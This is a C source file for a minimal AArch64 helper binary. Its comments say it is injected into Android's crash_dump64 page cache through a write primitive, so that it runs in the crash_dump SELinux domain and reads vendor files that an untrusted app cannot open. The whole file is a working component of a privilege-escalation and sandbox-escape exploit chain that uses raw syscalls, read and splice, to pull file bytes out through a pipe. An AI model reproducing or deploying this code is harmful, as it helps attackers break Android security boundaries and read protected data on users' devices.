/*
 * Splicehelper — minimal freestanding binary patched into crash_dump64's page
 * cache via the CBC write primitive. Runs as crash_dump SELinux domain, which
 * can open vendor_file objects that untrusted_app cannot.
 *
 * Two modes:
 *   argv[3] == "r" : read 16 bytes from file at offset, write to fd 0 (pipe)
 *   argv[3] absent : splice 16 bytes of file page into fd 1 (pipe)
 *
 * Uses raw syscalls — no libc, no dynamic linker.
 * SPDX-License-Identifier: GPL-2.0-only
 */
#include <syscall.h>
#include <stdlib.h>
#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>

#define OUT_FD  0
#define PIPE_FD 1

__attribute__((naked)) static long rawSyscall1(unsigned long arg0, unsigned long nr) {
    asm volatile("mov x8, x1\nsvc 0\nret\n":::"x8");
}

__attribute__((naked)) static long rawSyscall3(
    unsigned long arg0, unsigned long arg1, unsigned long arg2, unsigned long nr) {
    asm volatile("mov x8, x3\nsvc 0\nret\n":::"x8");
}

__attribute__((naked)) static long rawSyscall6(
    unsigned long arg0, unsigned long arg1, unsigned long arg2,
    unsigned long arg3, unsigned long arg4, unsigned long arg5, unsigned long nr) {
    asm volatile("mov x8, x6\nsvc 0\nret\n":::"x8");
}

static unsigned long parseDecimal(char *text) {
    unsigned long value = 0;
    while (*text) {
        value = value * 10 + (unsigned long)(*text - '0');
        text++;
    }
    return value;
}

static int stringsEqual(const char *first, const char *second) {
    while (*first && *second && *first == *second) { first++; second++; }
    return *first == *second;
}

void startFromStack(void *argBlock) {
    int argc = (int)*(long *)argBlock;
    char **argv = (char **)argBlock + 1;

    if (argc < 3 || argc > 4)
        rawSyscall1(1, __NR_exit_group);

    off64_t fileOffset = (off64_t)parseDecimal(argv[1]);
    char *targetPath = argv[2];
    char *mode = (argc >= 4) ? argv[3] : (char *)0;

    int fileFd = (int)rawSyscall3(
        (unsigned long)AT_FDCWD,
        (unsigned long)targetPath,
        (unsigned long)O_RDONLY,
        __NR_openat);

    if (fileFd < 0)
        rawSyscall1(1, __NR_exit_group);

    if (mode && stringsEqual(mode, "r")) {
        rawSyscall3((unsigned long)fileFd, (unsigned long)fileOffset, SEEK_SET, __NR_lseek);
        unsigned char buffer[16];
        long bytesRead = rawSyscall3((unsigned long)fileFd, (unsigned long)buffer, 16, __NR_read);
        if (bytesRead != 16)
            rawSyscall1(1, __NR_exit_group);
        if (rawSyscall3(OUT_FD, 0, SEEK_CUR, __NR_lseek) != (long)-29L)
            rawSyscall1(3, __NR_exit_group);
        long bytesWritten = rawSyscall3(OUT_FD, (unsigned long)buffer, 16, __NR_write);
        rawSyscall1((unsigned long)(bytesWritten == 16 ? 0 : 2), __NR_exit_group);
    }

    long spliceResult = rawSyscall6(
        (unsigned long)fileFd,
        (unsigned long)&fileOffset,
        PIPE_FD,
        (unsigned long)NULL,
        16,
        SPLICE_F_MOVE,
        __NR_splice);
    rawSyscall1((unsigned long)(spliceResult == 16 ? 0 : 1), __NR_exit_group);
}

__attribute__((naked)) void _start() {
    asm(".extern startFromStack\nmov x0, sp\nb startFromStack\n");
}
